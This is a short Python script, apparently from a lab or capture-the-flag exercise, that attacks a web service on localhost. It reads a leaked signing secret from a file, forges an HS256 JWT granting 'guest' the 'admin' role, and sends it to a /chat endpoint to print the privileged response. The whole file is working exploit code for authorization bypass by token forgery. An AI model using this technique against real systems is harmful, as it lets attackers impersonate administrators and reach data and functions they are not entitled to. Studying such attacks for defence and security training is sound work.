import os
import jwt
import requests

BASE = "http://127.0.0.1:5001"
SECRET_FILE = os.path.join(os.path.dirname(__file__), "leaked_secret.txt")

with open(SECRET_FILE, "r", encoding="utf-8") as f:
    secret = f.read().strip()

payload = {"username": "guest", "role": "admin"}
token = jwt.encode(payload, secret, algorithm="HS256")

r = requests.get(f"{BASE}/chat", headers={"Authorization": f"Bearer {token}"})
print("STATUS:", r.status_code)
print(r.text)
print(token)